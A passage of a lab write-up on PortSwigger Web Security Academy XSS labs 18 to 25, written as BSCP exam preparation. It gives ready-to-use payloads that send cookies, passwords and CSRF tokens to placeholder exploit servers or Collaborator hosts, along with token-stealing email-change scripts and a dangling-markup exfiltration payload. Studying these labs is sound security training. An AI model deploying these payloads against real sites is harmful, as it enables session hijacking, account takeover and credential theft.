**Analysis :** When we analyze the application with input like `test` or `<script>`, we can see it is encoded inside the heading tag but not in the script tag. Also, the `'` usage is escaped with a backslash `\`.

![Lab 18 - input encoded in the heading](/images/XSS/Lab18-1.jpg)

![Lab 18 - input not encoded in the script context](/images/XSS/Lab18-2.jpg)

![Lab 18 - the single quote escaped with a backslash](/images/XSS/Lab18-3.jpg)

**Exploitation :** So we just try `</script><script>alert(window.origin)</script>`, and we solved the lab. Because the input is not encoded in the script tag context, we can close the existing `<script>` block and open a new one - the browser first HTML-parses the page to find the script blocks and only later parses the JavaScript, so the payload is parsed and executed as a normal new script.

Payloads - `</script><script>alert(window.origin)</script>`

Cookie Stealing Payloads -

```html
</script><script>fetch('https://YOUR-EXPLOIT-SERVER/?c='+document.cookie)</script>
```

```html
</script><script>document.location='https://YOUR-EXPLOIT-SERVER/?c='+document.cookie</script>
```

*The same break-out appears in the BSCP exam-prep repos as `</script><script>document.location="http://burp.oastify.com/?c="+document.cookie</script>`.*

### Lab 19 : Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped

**Goal :** Perform a cross-site scripting attack that breaks out of the JavaScript string and calls the alert function.

**Analysis :** When we test the lab with `<test'"`, we can see that everything is encoded except for the single quote, which is escaped with a backslash.

**Exploitation :** So we try to escape with `\'` and it works:

```javascript
<script>
var searchTerms = '\\'';
document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```

Payload - `test\';alert(1);//`

How this payload works: the application escapes `'` with `\`. We supply our own `\` before the quote, so the browser sees `\\'` - the first backslash escapes the second one (so it stays a literal backslash inside the string), and the quote is now free to terminate the string. Then `;alert(1);` executes as plain JavaScript and `//` comments out the rest of the line.

![Lab 19 - breaking out of the escaped string](/images/XSS/Lab19-1.jpg)

Cookie Stealing Payloads -

```html
test\';fetch('https://YOUR-EXPLOIT-SERVER/?c='+document.cookie);//
```

```html
test\';document.location='https://YOUR-EXPLOIT-SERVER/?c='+document.cookie;//
```

*BSCP exam-prep variant: `\';document.location=`http://burp.oastify.com/?c=`+document.cookie;//` - the same break-out structure.*

### Lab 20 : Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

**Goal :** Submit a comment that calls the alert function when the comment author's name is clicked.

**Analysis :** When we input some testing strings like `<>'"` in the comment section and `asdf` in the name, we can see the application accepts it in the onclick place:

```javascript
onclick="var tracker={track(){}};tracker.track('http://gadak.com');">asdf
```

So we will try to test there for bypassing.

How this works: the author name is rendered inside a link whose `onclick` attribute calls `tracker.track('...')` - the value we submit lands inside a single-quoted JavaScript string inside that attribute. The browser HTML-decodes attribute values *before* the JavaScript is parsed, so an entity such as `&apos;` becomes a real `'` at that moment. The application escapes real quotes and backslashes, but the browser decodes entities afterwards - so the entity bypasses the filter.

**Exploitation :**

```javascript
onclick="var tracker={track(){}};tracker.track('http://gadak.com'-alert(window.origin)-'');">asdf
```

Payload - `http://foo?&apos;-alert(1)-&apos;`

How this payload works: `&apos;` is the HTML entity for a single quote; the browser decodes it to `'` when it processes the attribute value, which breaks out of the `tracker.track('...')` string. The `-` and `''` keep the JavaScript syntactically valid - `'...'-alert(1)-''` is just arithmetic on a string, and the `alert(1)` runs in the middle. When the user clicks the author's name, the onclick handler fires and the alert appears.

Cookie stealing payloads -

`http://foo?&apos;-fetch('https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie)-&apos;`

`http://foo?&apos;-eval(atob('BASE64-EXFIL-CODE'))-&apos;` with the payload before base64 encoding:

```javascript
document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

*The payload `http://foo?&apos;-alert(1)-&apos;` is confirmed by the BSCP exam-prep repos for this exact lab.*

### Lab 21 : Reflected XSS into a template literal with angle brackets, single and double quotes, backslash and backticks Unicode-escaped

**Goal :** Perform a cross-site scripting attack that breaks out of the template literal and calls the alert function.

**Analysis :** When we put a normal value and view the page source, we can see there is our input, which is in a back-tick string:

```javascript
<script>
  var message = `1 search results for 'test'`;
  document.getElementById('searchMessage').innerText = message;
</script>
```

So we will bypass that.

**Exploitation :**

Payload - `${alert(window.origin)}`

Why this payload works: a JavaScript template literal (a backtick string) evaluates every `${...}` expression inside it when the string is created and embeds the result in the text. The application Unicode-escapes every quote, backslash and backtick, so breaking out of the literal is impossible - but escaping those characters does not stop us from injecting `${...}`, because those characters are never escaped. The expression is evaluated as ordinary JavaScript, so `${alert(window.origin)}` calls alert directly, with no break-out needed at all.

![Lab 21 - the template literal expression executed](/images/XSS/Lab21.png)

Cookie Stealing Payloads -

```html
${fetch('https://YOUR-EXPLOIT-SERVER/?c='+document.cookie)}
```

```html
${document.location='https://YOUR-EXPLOIT-SERVER/?c='+document.cookie}
```

### Lab 22 : Exploiting cross-site scripting to steal cookies

**Goal :** Exploit the vulnerability to exfiltrate the victim's session cookie, then use this cookie to impersonate the victim.

**Analysis :** In the comment section, we will try to enumerate which field is vulnerable by using console.log:

```html
<script>console.log("hello")</script>
```

The comment box is vulnerable because we can see there is output `hello`.

![Lab 22 - confirming the comment field executes JavaScript](/images/XSS/Lab22-1.png)

**Exploit :**

Payloads - we can use both of these payloads:

```html
<script>
fetch('https://YOUR-EXPLOIT-SERVER', {
    method: 'POST',
    body: document.cookie,
    mode: 'no-cors'
});
</script>
```

then look for HTTP → requests to the collaborator.

```html
<script>
fetch('https://YOUR-COLLABORATOR.oastify.com/?c=' + document.cookie)
</script>
```

How these payloads work:

- **First payload (POST)** - `fetch()` sends the cookie string in the request `body` with `mode: 'no-cors'`. The response is unreadable, but the request is still delivered, so the cookie reaches the Collaborator in the POST body. `method: 'POST'`, `mode: 'no-cors'`, `body: document.cookie` is **exactly the official PortSwigger solution** for this lab - and it is also the payload used in the BSCP exam-prep repos (botesjuan keeps `{method: 'POST', mode: 'no-cors', body: document.cookie}` unchanged).
- **Second payload (GET)** - it concatenates the cookie into a URL query string and the browser issues a GET; the Collaborator logs the `?c=` parameter. It also works, but keep the **full generated Collaborator subdomain** in the URL - a plain typo or a copied-short subdomain is the usual reason it appears to "not work".

Which one to use in the exam: **standardize on the POST `fetch` with `mode: 'no-cors'`**. It is the official PortSwigger/BSCP solution, it avoids URL-length limits and encoding issues with special characters in cookies, and the cookie arrives intact in the POST body. Use the GET variant only as a fallback, and always click "Poll now" in Collaborator (wait a few seconds and poll again if nothing appears). Note the lab firewall blocks interactions with arbitrary external systems, so you must use Burp Collaborator's default public server.

Additional BSCP exam-prep variants for the same stored XSS point:

```html
<script>document.write('<img src="https://YOUR-EXPLOIT-SERVER?c='+document.cookie+'" />');</script>
```

```html
<img src="1" onerror="window.location='https://YOUR-EXPLOIT-SERVER/cookie='+document.cookie">
```

**Finishing the lab:** after polling, take the victim's cookie value from the POST body, then reload the main blog page with Burp Proxy/Repeater and replace your own session cookie with the captured one (or open `/my-account` with it) to prove the session hijack. Check the cookie attributes in DevTools first - if `HttpOnly` is set, `document.cookie` is empty and this method cannot work.

### Lab23 : Exploiting cross-site scripting to capture passwords

Goal : exploit the vulnerability to exfiltrate the victim's username and password then use these credentials to log in to the victim's account. 

Analysis : 

When we put the <script>alert(1)</script> in comment section  of comment box we can see there is alert which can be exploitable

Exploit : 

We put this below payload in comment section field and got the administrator:password 

Payload - 

```bash
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
method:'POST',
mode: 'no-cors',
body:username.value+':'+this.value
});">
```

Steps - comment field is stored XSS, so the payload runs for every viewer:

1. Insert fake `username` + `password` inputs into the comment - the victim's password manager auto-fills them.
2. `onchange` on the password field fires a `fetch()` `POST`, `mode: 'no-cors'`, body = `username:password` -> your Collaborator.
3. Poll Collaborator -> copy credentials -> log in.

Exam payloads - both study repos use exactly this shape:

```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
method:'POST',
mode: 'no-cors',
body:username.value+':'+this.value
});">
```

Add `autocomplete` when the manager does not fill the first version:

```html
<input name="username" id="username" autocomplete="username">
<input type="password" id="password" name="password" autocomplete="password" onchange="if(this.value.length)fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
method:'POST',
mode: 'no-cors',
body:username.value+':'+this.value
});">
```

If there is no password manager, fall back to the cookie stealer instead (works only when the session cookie has no `HttpOnly` - check in DevTools):

```html
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {method: 'POST', mode: 'no-cors', body: document.cookie});
</script>
```

Two lines to remember: credentials work even with `HttpOnly` cookies (you are not stealing the cookie), and credentials also unlock any other account where the victim reused the password. 

![Lab 23 - ](/images/XSS/Lab23.png)

### Lab24 : Exploiting XSS to bypass CSRF defenses

**Goal :** exploit the vulnerability to steal a CSRF token, which you can then use to change the email address of someone who views the blog post comments. 

**Analysis :** 

When we analyze the email update function, we can see there is 

```bash
POST /my-account/change-email HTTP/2
Host: 0a9700450469d2118005763e005b0070.web-security-academy.net
Cookie: session=KlHnMZ9D3IMEAR8g3FDZ1kFCPVwxpFPO
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 55
Origin: https://0a9700450469d2118005763e005b0070.web-security-academy.net
Referer: https://0a9700450469d2118005763e005b0070.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive

email=sdfasf%40ca&csrf=MZGm4AWpcjELd3KEquc6hV1Y9TiZ8E35
```

The email update endpoint is protected by a CSRF token, and we can abuse that token to impersonate the other user or the admin.

Concept in one line: normal CSRF is one-way (you send as the victim but can never read the response); XSS is two-way - your script runs in the victim's origin, so the token that protects `/my-account/change-email` is just text in a response you can read.

Steps:

1. XSS fires for whoever views the comment - no victim action needed.
2. Script does `GET /my-account` as the victim (cookie auto-attached) -> the response contains their hidden `csrf` value.
3. Read the token, then `POST /my-account/change-email` with `csrf=<token>&email=<your address>`.
4. Silent change - no popup, nothing visible. Proof = victim's `/my-account` now shows your email.

**Exploitation :** 


Payload - 

```javascript 
<script>
var req = new XMLHttpRequest();
req.onload = function () {
    // Step A: parse the victim's /my-account HTML, grab their CSRF token
    var doc = new DOMParser().parseFromString(this.responseText, 'text/html');
    var input = doc.querySelector('input[name="csrf"]');
    if (!input) return;
    var token = input.value;

    // Step B: POST the email change, using their token, URL-encoded
    var body = 'csrf=' + encodeURIComponent(token) +
               '&email=' + encodeURIComponent('pwned@evil.com');

    var change = new XMLHttpRequest();
    change.open('POST', '/my-account/change-email', true);
    change.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    change.send(body);
};
req.open('GET', '/my-account', true);   // step 1: fetch account page (as victim)
req.send();                              // actually send it (parentheses!)
</script>

````

The script in 4 steps: `GET /my-account` (victim's cookie rides along) -> `DOMParser` finds `input[name="csrf"]` -> `input.value` is their token -> `POST /my-account/change-email` with `csrf=<token>&email=<yours>`. You never see the token because it only exists inside the response your script reads in memory; the lab flips to solved because the *email changed* - that server-side action is the whole proof. 

CSRF stealing in Exam - 

```javascript 
<script>
(async () => {
  try {
    // 1. Fetch the page with the CSRF token
    const response = await fetch('/my-account', { credentials: 'include' });
    const html = await response.text();

    // 2. Parse HTML and extract the token
    const doc = new DOMParser().parseFromString(html, 'text/html');
    const tokenInput = doc.querySelector('input[name="csrf"]');
    if (!tokenInput) throw new Error('CSRF token not found');
    const csrfToken = tokenInput.value;

    // 3. Send the privileged request with the stolen token
    await fetch('/my-account/change-email', {
      method: 'POST',
      credentials: 'include',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        'csrf': csrfToken,
        'email': 'pwned@your-collaborator-domain.net'
      })
    });
  } catch (e) { /* Silently fail */ }
})();
</script>

````

Exam-ready: the `async`/`fetch` version is the cleanest to type fast, and the regex XHR below is the repos' most compact fallback when the token is a plain hidden input.

Most compact exam variant (regex-based, no DOMParser, works when the token is a hidden input):

```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
var changeReq = new XMLHttpRequest();
changeReq.open('post', '/my-account/change-email', true);
changeReq.send('csrf='+token+'&email=attacker@evil.com');
}
</script>
```

Exam notes:

- This is the stage-1 to stage-2 bridge: stored XSS -> steal admin's token -> change admin's email to your exploit-server address -> "forgot password" -> log in as admin.
- Keep both requests same-origin (`/my-account`, `/my-account/change-email`) so the cookie is attached, and URL-encode the token in the body.
- If the POST returns 400, Burp shows the expected parameter name - the response body tells you what the form wants. 


### Lab25 : Reflected XSS protected by very strict CSP, with dangling markup attack

**Goal :** exfiltrate the CSRF token that guards the email-change function - without executing any JavaScript - and use it to act as the victim (change their email, then continue the attack chain).

**Analysis :** 

We can see there is a csrf token in the email change function. 

```bash
POST /my-account/change-email HTTP/2
Host: 0ad2006e037bc57a8335cae300a0002b.web-security-academy.net
Cookie: session=Ucmze6avD7JgwruqyeUJKA3TPEjVm2FH
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 53
Origin: https://0ad2006e037bc57a8335cae300a0002b.web-security-academy.net
Referer: https://0ad2006e037bc57a8335cae300a0002b.web-security-academy.net/my-account?id=wiener
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive

email=test%40ca&csrf=i8aAjwzFP4Zirk46ubs2JQMejbSOg9Jf
```

When we inspect we can also see there is `type="email"` on the update field - that client-side check only matters if you try to deliver the payload through the form itself, because the browser rejects non-email strings as you type them. Flipping the input to `type="text"` in DevTools removes that check. The URL-parameter route (`/my-account?email=...`) needs none of this, and that is the route we take.

**Exploitation :** 

```javascript 
<script>
location = 'https://0ad2006e037bc57a8335cae300a0002b.web-security-academy.net/my-account?email=hacker@evil-user.net%22%3E%3Cbutton%20class=%22button%22%20type=%22submit%22%3EClick%20me%3C/button%3E%3Cbase%20target=%22';
</script>

```

Why no script: the response header carries a strict CSP, so any `<script>` you inject never fires (console shows "Refused to execute inline script"). Scripts are dead - the reflection is still there, so exfiltrate with HTML only. That is the whole point of dangling markup: no code executes, the *page* sends the data for you.

Why the payload works, 4 steps:

1. `?email=` reflects inside a double-quoted attribute on the account page - here the update button's `formaction`.
2. `foo@bar` fills it, `">` closes the attribute and the tag -> plain HTML context.
3. `<button formaction="https://exploit-YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit">Click me</button>` lands inside the same form as the hidden `<input name="csrf">`.
4. Victim clicks "Click me" -> browser POSTs the whole form (token included) to your exploit server -> `csrf=<token>` in the access log.

Your `%3Cbase%20target` tail is the same `">` break-out with the target folded into a dangling attribute - both solved the lab, but memorize the `formaction` form. Generic fallbacks for any target: `?email=x"><a href="https://exploit-YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit?` or `?email=x"><form action="https://exploit-YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit"><input type=submit value="Click me">`.

How to identify in the exam when insertion points "do nothing":

1. Not DOM-based -> DOM Invader traces nothing and Burp will not call it XSS; check it by hand.
2. Put a unique string (`dm-7f3k9`) in every account-page parameter, `Ctrl+U`, and search - reflected inside an attribute with `"` and `>` unencoded = you can break out.
3. Strict CSP response header = confirm the dangling route, stop wasting time on script payloads.

Which payload in the exam: the official one, delivered from your exploit server (the delivery `location=` script lives on *your* server, so the lab's CSP does not apply to it):

```html
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/my-account?email=foo@bar"><button formaction="https://exploit-YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit">Click me</button>';
</script>
```

Success = access log shows the request with `csrf=<value>`. It is click-based, so poll again and re-deliver if nothing appears.

"Nothing changed, only the checkmark" in the exam: expected - only the token left the page. There is no per-exploit checkmark in the BSCP exam at all; your proof is the access log plus a state change you verify yourself (victim's email is now yours -> password reset -> login). If the indicator lags, verify from your own evidence and move on; you can re-check later. Empty log? victim did not click (re-deliver), payload not fully URL-encoded (`"` broke the request), or the attribute is single-quoted (`'>` instead of `">`). 
